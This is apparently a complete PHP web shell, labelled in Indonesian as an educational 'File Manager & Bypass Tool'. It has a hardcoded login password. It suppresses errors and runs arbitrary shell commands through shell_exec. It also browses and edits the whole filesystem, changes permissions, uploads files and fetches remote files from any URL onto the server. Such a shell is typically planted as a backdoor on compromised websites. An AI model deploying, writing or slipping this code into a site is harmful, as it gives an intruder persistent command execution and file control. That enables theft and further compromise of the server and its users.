<?php
session_start();
error_reporting(0);
set_time_limit(0);
@ini_set('display_errors', 0);

// ==================== KONFIGURASI ====================
$password = 'JagoKandang#05'; // Ganti dengan password Anda (untuk akses sederhana)
$enable_auth = true;      // Aktifkan autentikasi sederhana

// Jika autentikasi diaktifkan, periksa session
if ($enable_auth) {
    if (!isset($_SESSION['logged_in'])) {
        if (isset($_POST['pass']) && $_POST['pass'] === $password) {
            $_SESSION['logged_in'] = true;
        } else {
            // Tampilkan form login
            echo '<form method="post">Password: <input type="password" name="pass"><input type="submit" value="Login"></form>';
            exit;
        }
    }
}

// ==================== FUNGSI BANTU ====================
function flash($msg, $status = 'Info', $type = 'info', $redirect = null) {
    $_SESSION['flash'] = ['msg' => $msg, 'status' => $status, 'type' => $type];
    if ($redirect) {
        header("Location: $redirect");
        exit;
    }
}

function show_flash() {
    if (isset($_SESSION['flash'])) {
        $f = $_SESSION['flash'];
        echo "<div class='alert alert-{$f['type']}'><strong>{$f['status']}:</strong> {$f['msg']}</div>";
        unset($_SESSION['flash']);
    }
}

function perms($file) {
    $perms = fileperms($file);
    $info = '';
    // tipe file
    $info .= ($perms & 0x4000) ? 'd' : (($perms & 0x8000) ? '-' : '?');
    // owner
    $info .= ($perms & 0x0100) ? 'r' : '-';
    $info .= ($perms & 0x0080) ? 'w' : '-';
    $info .= ($perms & 0x0040) ? (($perms & 0x0800) ? 's' : 'x') : (($perms & 0x0800) ? 'S' : '-');
    // group
    $info .= ($perms & 0x0020) ? 'r' : '-';
    $info .= ($perms & 0x0010) ? 'w' : '-';
    $info .= ($perms & 0x0008) ? (($perms & 0x0400) ? 's' : 'x') : (($perms & 0x0400) ? 'S' : '-');
    // other
    $info .= ($perms & 0x0004) ? 'r' : '-';
    $info .= ($perms & 0x0002) ? 'w' : '-';
    $info .= ($perms & 0x0001) ? (($perms & 0x0200) ? 't' : 'x') : (($perms & 0x0200) ? 'T' : '-');
    return $info;
}

function owner($file) {
    $owner = function_exists('posix_getpwuid') ? posix_getpwuid(fileowner($file))['name'] : fileowner($file);
    $group = function_exists('posix_getgrgid') ? posix_getgrgid(filegroup($file))['name'] : filegroup($file);
    return "$owner/$group";
}

function size($file) {
    $size = filesize($file);
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $i = 0;
    while ($size >= 1024 && $i < 4) {
        $size /= 1024;
        $i++;
    }
    return round($size, 2) . ' ' . $units[$i];
}

// ==================== PROSES PERMINTAAN ====================
$dir = isset($_GET['dir']) ? realpath($_GET['dir']) : getcwd();
if (!$dir || !is_dir($dir)) $dir = getcwd();
chdir($dir);

// Buat folder
if (isset($_POST['new_folder'])) {
    $new = $dir . '/' . $_POST['new_folder'];
    if (mkdir($new)) flash('Folder berhasil dibuat', 'Sukses', 'success', "?dir=" . urlencode($dir));
    else flash('Gagal membuat folder', 'Error', 'danger', "?dir=" . urlencode($dir));
}

// Buat file
if (isset($_POST['new_file']) && isset($_POST['content'])) {
    $new = $dir . '/' . $_POST['new_file'];
    if (file_put_contents($new, $_POST['content'])) flash('File berhasil dibuat', 'Sukses', 'success', "?dir=" . urlencode($dir));
    else flash('Gagal membuat file', 'Error', 'danger', "?dir=" . urlencode($dir));
}

// Hapus
if (isset($_GET['del'])) {
    $target = $dir . '/' . $_GET['del'];
    if (is_file($target) && unlink($target)) flash('File dihapus', 'Sukses', 'success', "?dir=" . urlencode($dir));
    elseif (is_dir($target) && rmdir($target)) flash('Folder dihapus', 'Sukses', 'success', "?dir=" . urlencode($dir));
    else flash('Gagal menghapus', 'Error', 'danger', "?dir=" . urlencode($dir));
}

// Rename
if (isset($_POST['rename_old']) && isset($_POST['rename_new'])) {
    $old = $dir . '/' . $_POST['rename_old'];
    $new = $dir . '/' . $_POST['rename_new'];
    if (rename($old, $new)) flash('Berhasil rename', 'Sukses', 'success', "?dir=" . urlencode($dir));
    else flash('Gagal rename', 'Error', 'danger', "?dir=" . urlencode($dir));
}

// Edit file (simpan)
if (isset($_POST['save_file']) && isset($_POST['file_content'])) {
    $file = $dir . '/' . $_POST['save_file'];
    if (file_put_contents($file, $_POST['file_content'])) flash('File disimpan', 'Sukses', 'success', "?dir=" . urlencode($dir) . "&edit=" . urlencode($_POST['save_file']));
    else flash('Gagal menyimpan', 'Error', 'danger', "?dir=" . urlencode($dir) . "&edit=" . urlencode($_POST['save_file']));
}

// Ubah permission
if (isset($_POST['chmod_file']) && isset($_POST['chmod_val'])) {
    $file = $dir . '/' . $_POST['chmod_file'];
    $perm = octdec($_POST['chmod_val']);
    if (chmod($file, $perm)) flash('Permission diubah', 'Sukses', 'success', "?dir=" . urlencode($dir));
    else flash('Gagal ubah permission', 'Error', 'danger', "?dir=" . urlencode($dir));
}

// Upload file
if (isset($_FILES['upload'])) {
    $target_dir = $dir . '/';
    $total = count($_FILES['upload']['name']);
    $success = 0;
    for ($i = 0; $i < $total; $i++) {
        $dest = $target_dir . basename($_FILES['upload']['name'][$i]);
        if (move_uploaded_file($_FILES['upload']['tmp_name'][$i], $dest)) $success++;
    }
    flash("$success dari $total file berhasil diupload", 'Upload', $success ? 'success' : 'danger', "?dir=" . urlencode($dir));
}

// Upload dari URL
if (isset($_POST['url']) && isset($_POST['filename'])) {
    $url = $_POST['url'];
    $filename = $dir . '/' . $_POST['filename'];
    $data = @file_get_contents($url);
    if ($data && file_put_contents($filename, $data)) flash('File berhasil diupload dari URL', 'Sukses', 'success', "?dir=" . urlencode($dir));
    else flash('Gagal upload dari URL', 'Error', 'danger', "?dir=" . urlencode($dir));
}

// Eksekusi perintah
$cmd_result = '';
if (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    if (function_exists('shell_exec')) {
        $cmd_result = shell_exec($cmd . ' 2>&1');
    } else {
        $cmd_result = 'shell_exec tidak tersedia';
    }
}

// ==================== TAMPILAN HTML ====================
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>File Manager & Bypass Tool (Edukasi)</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap-icons@1.8.1/font/bootstrap-icons.css">
    <style>
        body { background-color: #1a1a1a; color: #e0e0e0; }
        .card { background-color: #2d2d2d; border: none; }
        .table { color: #e0e0e0; }
        .table-hover tbody tr:hover { background-color: #3a3a3a; }
        a { color: #9ecbff; }
        .btn-outline-light { color: #e0e0e0; border-color: #555; }
        .btn-outline-light:hover { background-color: #555; color: white; }
        .breadcrumb { background-color: #333; padding: 8px; border-radius: 5px; }
        .breadcrumb a { color: #9ecbff; text-decoration: none; }
    </style>
</head>
<body>
<div class="container-fluid mt-3">
    <?php show_flash(); ?>
    <div class="card p-3">
        <div class="d-flex justify-content-between align-items-center">
            <h4><i class="bi bi-hdd-stack"></i> File Manager (Edukasi)</h4>
            <span class="badge bg-info">Current: <?= htmlspecialchars($dir) ?></span>
        </div>
        <hr>
        <!-- Breadcrumb -->
        <nav aria-label="breadcrumb">
            <ol class="breadcrumb">
                <?php
                $parts = explode('/', $dir);
                $path = '';
                foreach ($parts as $part) {
                    if ($part == '') continue;
                    $path .= '/' . $part;
                    echo '<li class="breadcrumb-item"><a href="?dir=' . urlencode($path) . '">' . htmlspecialchars($part) . '</a></li>';
                }
                ?>
            </ol>
        </nav>

        <!-- Toolbar -->
        <div class="row mb-3">
            <div class="col-md-6">
                <button class="btn btn-outline-light btn-sm" data-bs-toggle="collapse" data-bs-target="#newFolderCollapse"><i class="bi bi-folder-plus"></i> New Folder</button>
                <button class="btn btn-outline-light btn-sm" data-bs-toggle="collapse" data-bs-target="#newFileCollapse"><i class="bi bi-file-plus"></i> New File</button>
                <button class="btn btn-outline-light btn-sm" data-bs-toggle="collapse" data-bs-target="#uploadUrlCollapse"><i class="bi bi-link"></i> Upload URL</button>
            </div>
            <div class="col-md-6">
                <form method="post" enctype="multipart/form-data" class="d-flex">
                    <input type="file" name="upload[]" multiple class="form-control form-control-sm me-2">
                    <button type="submit" class="btn btn-outline-light btn-sm"><i class="bi bi-upload"></i> Upload</button>
                </form>
            </div>
        </div>

        <!-- Collapsible forms -->
        <div class="collapse mb-3" id="newFolderCollapse">
            <form method="post" class="row g-2">
                <div class="col-auto"><input type="text" name="new_folder" class="form-control form-control-sm" placeholder="Folder name"></div>
                <div class="col-auto"><button type="submit" class="btn btn-outline-light btn-sm">Create</button></div>
            </form>
        </div>
        <div class="collapse mb-3" id="newFileCollapse">
            <form method="post">
                <div class="row g-2">
                    <div class="col-md-3"><input type="text" name="new_file" class="form-control form-control-sm" placeholder="Filename.php"></div>
                    <div class="col-md-9"><textarea name="content" rows="3" class="form-control form-control-sm" placeholder="File content..."></textarea></div>
                    <div class="col-auto"><button type="submit" class="btn btn-outline-light btn-sm">Create</button></div>
                </div>
            </form>
        </div>
        <div class="collapse mb-3" id="uploadUrlCollapse">
            <form method="post" class="row g-2">
                <div class="col-md-5"><input type="text" name="url" class="form-control form-control-sm" placeholder="https://example.com/file.php"></div>
                <div class="col-md-4"><input type="text" name="filename" class="form-control form-control-sm" placeholder="save as"></div>
                <div class="col-md-3"><button type="submit" class="btn btn-outline-light btn-sm">Upload URL</button></div>
            </form>
        </div>

        <!-- Command execution -->
        <div class="card mt-3 bg-dark">
            <div class="card-header"><i class="bi bi-terminal"></i> Command Execution</div>
            <div class="card-body">
                <form method="post" class="row g-2">
                    <div class="col-md-10"><input type="text" name="cmd" class="form-control form-control-sm" placeholder="whoami"></div>
                    <div class="col-md-2"><button type="submit" class="btn btn-outline-light btn-sm w-100">Execute</button></div>
                </form>
                <?php if ($cmd_result !== ''): ?>
                    <pre class="bg-black text-success p-2 mt-2" style="border-radius: 5px;"><?= htmlspecialchars($cmd_result) ?></pre>
                <?php endif; ?>
            </div>
        </div>

        <!-- File listing -->
        <div class="table-responsive mt-3">
            <table class="table table-sm table-hover">
                <thead>
                    <tr>
                        <th>Name</th>
                        <th>Type</th>
                        <th>Size</th>
                        <th>Perms</th>
                        <th>Owner</th>
                        <th>Modified</th>
                        <th>Actions</th>
                    </tr>
                </thead>
                <tbody>
                    <?php
                    $items = scandir($dir);
                    foreach ($items as $item) {
                        if ($item == '.' || $item == '..') continue;
                        $full = $dir . '/' . $item;
                        $is_dir = is_dir($full);
                        $icon = $is_dir ? 'bi-folder-fill' : 'bi-file-earmark';
                        $type = $is_dir ? 'Folder' : pathinfo($full, PATHINFO_EXTENSION);
                        $size_display = $is_dir ? '-' : size($full);
                        $perms_display = perms($full);
                        $owner_display = owner($full);
                        $mtime = date('Y-m-d H:i:s', filemtime($full));
                        ?>
                        <tr>
                            <td>
                                <i class="bi <?= $icon ?>"></i>
                                <?php if ($is_dir): ?>
                                    <a href="?dir=<?= urlencode($full) ?>"><?= htmlspecialchars($item) ?></a>
                                <?php else: ?>
                                    <a href="?dir=<?= urlencode($dir) ?>&view=<?= urlencode($item) ?>" data-bs-toggle="modal" data-bs-target="#viewModal" data-file="<?= htmlspecialchars($item) ?>"><?= htmlspecialchars($item) ?></a>
                                <?php endif; ?>
                            </td>
                            <td><?= htmlspecialchars($type) ?></td>
                            <td><?= $size_display ?></td>
                            <td><?= $perms_display ?></td>
                            <td><?= htmlspecialchars($owner_display) ?></td>
                            <td><?= $mtime ?></td>
                            <td>
                                <div class="btn-group btn-group-sm" role="group">
                                    <?php if (!$is_dir): ?>
                                        <a href="?dir=<?= urlencode($dir) ?>&edit=<?= urlencode($item) ?>" class="btn btn-outline-light" title="Edit"><i class="bi bi-pencil"></i></a>
                                    <?php endif; ?>
                                    <a href="?dir=<?= urlencode($dir) ?>&rename=<?= urlencode($item) ?>" class="btn btn-outline-light" title="Rename"><i class="bi bi-pencil-square"></i></a>
                                    <a href="?dir=<?= urlencode($dir) ?>&chmod=<?= urlencode($item) ?>" class="btn btn-outline-light" title="Chmod"><i class="bi bi-key"></i></a>
                                    <a href="?dir=<?= urlencode($dir) ?>&del=<?= urlencode($item) ?>" class="btn btn-outline-light" onclick="return confirm('Hapus <?= htmlspecialchars($item) ?>?')" title="Delete"><i class="bi bi-trash"></i></a>
                                    <?php if (!$is_dir): ?>
                                        <a href="?dir=<?= urlencode($dir) ?>&download=<?= urlencode($item) ?>" class="btn btn-outline-light" title="Download"><i class="bi bi-download"></i></a>
                                    <?php endif; ?>
                                </div>
                            </td>
                        </tr>
                    <?php } ?>
                </tbody>
            </table>
        </div>

        <!-- Modal untuk View File -->
        <div class="modal fade" id="viewModal" tabindex="-1">
            <div class="modal-dialog modal-lg">
                <div class="modal-content bg-dark">
                    <div class="modal-header">
                        <h5 class="modal-title">View File</h5>
                        <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
                    </div>
                    <div class="modal-body">
                        <pre id="fileContent" class="bg-black text-white p-2" style="max-height: 400px; overflow: auto;"></pre>
                    </div>
                </div>
            </div>
        </div>

        <!-- Form Edit File (jika ada parameter edit) -->
        <?php if (isset($_GET['edit'])): $edit_file = $dir . '/' . $_GET['edit']; if (is_file($edit_file)): ?>
            <div class="card mt-3 bg-dark">
                <div class="card-header">Editing: <?= htmlspecialchars($_GET['edit']) ?></div>
                <div class="card-body">
                    <form method="post">
                        <input type="hidden" name="save_file" value="<?= htmlspecialchars($_GET['edit']) ?>">
                        <textarea name="file_content" class="form-control bg-dark text-white" rows="15"><?= htmlspecialchars(file_get_contents($edit_file)) ?></textarea>
                        <button type="submit" class="btn btn-outline-light mt-2">Save</button>
                        <a href="?dir=<?= urlencode($dir) ?>" class="btn btn-outline-light mt-2">Cancel</a>
                    </form>
                </div>
            </div>
        <?php endif; endif; ?>

        <!-- Form Rename -->
        <?php if (isset($_GET['rename'])): $rename_item = $_GET['rename']; ?>
            <div class="card mt-3 bg-dark">
                <div class="card-header">Rename: <?= htmlspecialchars($rename_item) ?></div>
                <div class="card-body">
                    <form method="post">
                        <input type="hidden" name="rename_old" value="<?= htmlspecialchars($rename_item) ?>">
                        <div class="row">
                            <div class="col"><input type="text" name="rename_new" class="form-control" value="<?= htmlspecialchars($rename_item) ?>"></div>
                            <div class="col-auto"><button type="submit" class="btn btn-outline-light">Rename</button></div>
                        </div>
                    </form>
                </div>
            </div>
        <?php endif; ?>

        <!-- Form Chmod -->
        <?php if (isset($_GET['chmod'])): $chmod_item = $dir . '/' . $_GET['chmod']; if (file_exists($chmod_item)): ?>
            <div class="card mt-3 bg-dark">
                <div class="card-header">Change Permission: <?= htmlspecialchars($_GET['chmod']) ?></div>
                <div class="card-body">
                    <form method="post">
                        <input type="hidden" name="chmod_file" value="<?= htmlspecialchars($_GET['chmod']) ?>">
                        <div class="row">
                            <div class="col"><input type="text" name="chmod_val" class="form-control" value="<?= substr(sprintf('%o', fileperms($chmod_item)), -4) ?>"></div>
                            <div class="col-auto"><button type="submit" class="btn btn-outline-light">Apply</button></div>
                        </div>
                    </form>
                </div>
            </div>
        <?php endif; endif; ?>

        <!-- Download file -->
        <?php if (isset($_GET['download'])): 
            $file = $dir . '/' . $_GET['download'];
            if (is_file($file)) {
                header('Content-Description: File Transfer');
                header('Content-Type: application/octet-stream');
                header('Content-Disposition: attachment; filename="' . basename($file) . '"');
                header('Content-Length: ' . filesize($file));
                readfile($file);
                exit;
            }
        endif; ?>

    </div>
</div>

<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/js/bootstrap.bundle.min.js"></script>
<script>
// Untuk modal view file
document.querySelectorAll('[data-bs-target="#viewModal"]').forEach(link => {
    link.addEventListener('click', function(e) {
        e.preventDefault();
        let file = this.dataset.file;
        let dir = new URLSearchParams(window.location.search).get('dir') || '';
        fetch('?dir=' + encodeURIComponent(dir) + '&raw=' + encodeURIComponent(file))
            .then(res => res.text())
            .then(content => {
                document.getElementById('fileContent').textContent = content;
            });
    });
});
</script>
<?php
// Endpoint untuk raw file (untuk modal view)
if (isset($_GET['raw'])) {
    $raw = $dir . '/' . $_GET['raw'];
    if (is_file($raw)) {
        header('Content-Type: text/plain');
        readfile($raw);
    }
    exit;
}
?>
